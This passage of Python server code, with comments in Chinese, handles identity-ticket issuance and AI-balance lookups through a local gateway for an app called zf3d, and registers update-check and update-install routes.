            self._send_json({'ok': False, 'error': str(e)})

    def _handle_zf3d_identity_ticket(self):
        if not self._check_origin():
            return
        """GET /api/zf3d/identity-ticket - 朱峰线路身份票签发：
        校验本机 zf3d 登录态后向 8787 网关 /internal/issue_identity 换取
        HMAC 签名一次性身份票（Cookie zf_idt），前端凭票调用朱峰通道，明文 key 不出站。"""
        try:
            login_data = None
            try:
                # F2 读锁分离：纯 SELECT 不再排队全局 _db_lock
                row = db_read("SELECT value FROM app_data WHERE category='zf3d' AND key='login_data'", fetch='one')
                if row and row['value']:
                    login_data = json.loads(row['value'])
            except Exception as e:
                logging.debug(f"[zf3d] identity_ticket read login_data: {e}")
            if not login_data or not login_data.get('success'):
                self._send_json({'ok': False, 'error': 'not_login'})
                return
            uid = login_data.get('user_id') or (login_data.get('data') or {}).get('user_id')
            if uid in (None, ''):
                self._send_json({'ok': False, 'error': 'not_login'})
                return
            req = urllib.request.Request(
                f'http://127.0.0.1:{_ZF_PROXY_PORT}/internal/issue_identity',
                data=json.dumps({'user_id': int(uid)}).encode('utf-8'),
                method='POST')
            req.add_header('Content-Type', 'application/json')
            try:
                import zf_identity as _zfi
                _sec = _zfi.internal_secret()
                if _sec:
                    req.add_header('X-ZF-Internal', _sec)
            except Exception as e:  # 吞异常治理 2026-12-02 bravo
                _dbg("server/routes/mixin_zf3d.py:L580", e)  # 受控钩子(ZF_DEBUG默认no-op) 【吞异常治理 2026-12-02 bravo】
            try:
                resp = urllib.request.urlopen(req, timeout=10)
                # 【关键】把网关签发的 Set-Cookie(zf_idt) 原样转发给浏览器：
                # Cookie 按 host(127.0.0.1) 存储、不分端口，之后前端带 credentials 请求 8787 时会自动携带身份票
                sc = resp.headers.get('Set-Cookie')
                data = json.loads(resp.read().decode('utf-8'))
                if data.get('ok'):
                    self._send_json({'ok': True, 'user_id': int(uid),
                                     'expires_in': data.get('expires_in', 0)},
                                    extra_headers=[('Set-Cookie', sc)] if sc else None)
                    return
                self._send_json({'ok': False, 'error': data.get('error') or 'issue_failed'})
            except urllib.error.HTTPError as e:
                self._send_json({'ok': False, 'error': f'upstream_{e.code}'})
            except Exception as e:
                log.info(f'[zf3d] identity_ticket proxy call: {e}')
                self._send_json({'ok': False, 'error': 'proxy_unavailable'})
        except Exception as e:
            log.info(f'[zf3d] identity_ticket error: {e}')
            self._send_json({'ok': False, 'error': str(e)})

    def _handle_zf3d_ai_balance(self):
        if not self._check_origin():
            return
        """GET /api/zf3d/ai-balance - 代理本机 AI 网关 internal/me 查询当前用户 AI 余额"""
        try:
            cookies = self._zf3d_get_cookies()
            username = ''
            uid = None
            # F2 读锁分离：纯 SELECT 不再排队全局 _db_lock
            row = db_read("SELECT value FROM app_data WHERE category='zf3d' AND key='username'", fetch='one')
            if row:
                username = row['value']
            # 余额按本地 user_id 查（网关 internal/me 只认 user_id），与 ai_token 同源
            row = db_read("SELECT value FROM app_data WHERE category='zf3d' AND key='login_data'", fetch='one')
            if row and row['value']:
                try:
                    login_data = json.loads(row['value'])
                    uid = login_data.get('user_id') or (login_data.get('data') or {}).get('user_id')
                except Exception:
                    uid = None
            if not cookies or not username:
                self._send_json({'ok': False, 'logged_in': False, 'balance': 0, 'username': ''})
                return
            if uid in (None, ''):
                self._send_json({'ok': True, 'logged_in': True, 'username': username,
                                 'balance': 0, 'status': 'none'})
                return
            req = urllib.request.Request(
                f'http://127.0.0.1:{_ZF_PROXY_PORT}/internal/me',
                data=json.dumps({'user_id': int(uid)}).encode('utf-8'),
                method='POST')
            req.add_header('Content-Type', 'application/json')
            try:
                import zf_identity as _zfi
                _sec = _zfi.internal_secret()
                if _sec:
                    req.add_header('X-ZF-Internal', _sec)
            except Exception as e:  # 吞异常治理 2026-12-02 bravo
                _dbg("server/routes/mixin_zf3d.py:L640", e)  # 受控钩子(ZF_DEBUG默认no-op) 【吞异常治理 2026-12-02 bravo】
            try:
                resp = urllib.request.urlopen(req, timeout=8)
                data = json.loads(resp.read().decode('utf-8', errors='replace'))
                self._send_json({'ok': True, 'logged_in': True, 'username': username,
                                 'balance': data.get('balance', 0),
                                 'status': data.get('status', 'none')})
            except Exception as e:
                log.info(f'[zf3d] ai-balance upstream error: {e}')
                self._send_json({'ok': True, 'logged_in': True, 'username': username,
                                 'balance': 0, 'upstream_err': True})
        except Exception as e:
            log.info(f'[zf3d] ai-balance exception: {e}')
            self._send_json({'ok': False, 'balance': 0, 'err': str(e)})


# =====================================================================
# POST 路由注册（2026-12-06 bravo 接线攻坚）
# 三个升级 handler 此前是「有方法无路由」暗桩：POST /api/check-update 与
# /api/do-update 全库零注册（HTTP 实测 404 Unknown path），GET /api/update-status
# 被 models 层静态死桩假数据（version 5.0.0）抢答。本块把两条 POST 精确路由
# 挂进 dispatcher 注册表；挂在本模块（热更监视表内）→ 改文件即热更注册，无需重启。
# 幂等：同函数（module+qualname 相同）重注册被 dispatcher 判幂等；两路径均不在
# P1#21 保护名单。GET /api/update-status 转发已接 domain_legacy_get。
# =====================================================================
from routes.dispatcher import route_post as _upd_route_post


@_upd_route_post('/api/check-update')
def _h_api_check_update_bravo(self, path, parsed):
    """POST /api/check-update → 强制刷新检查；返回 has_update/latest_version/changelog/download_url（changelog 供前端 hover 更新内容气泡）"""
    self._handle_check_update()
    return


@_upd_route_post('/api/do-update')
def _h_api_do_update_bravo(self, path, parsed):
    """POST /api/do-update → 两步走升级：install=false 仅下载校验；install=true 启动就绪包；缺省兼容一条龙（见 _UPDATE_STATE 注释）"""
    try:
        data = self._read_body()
    except (OSError, ValueError, TypeError, UnicodeDecodeError):
        data = {}
    self._handle_do_update(data if isinstance(data, dict) else {})
    return
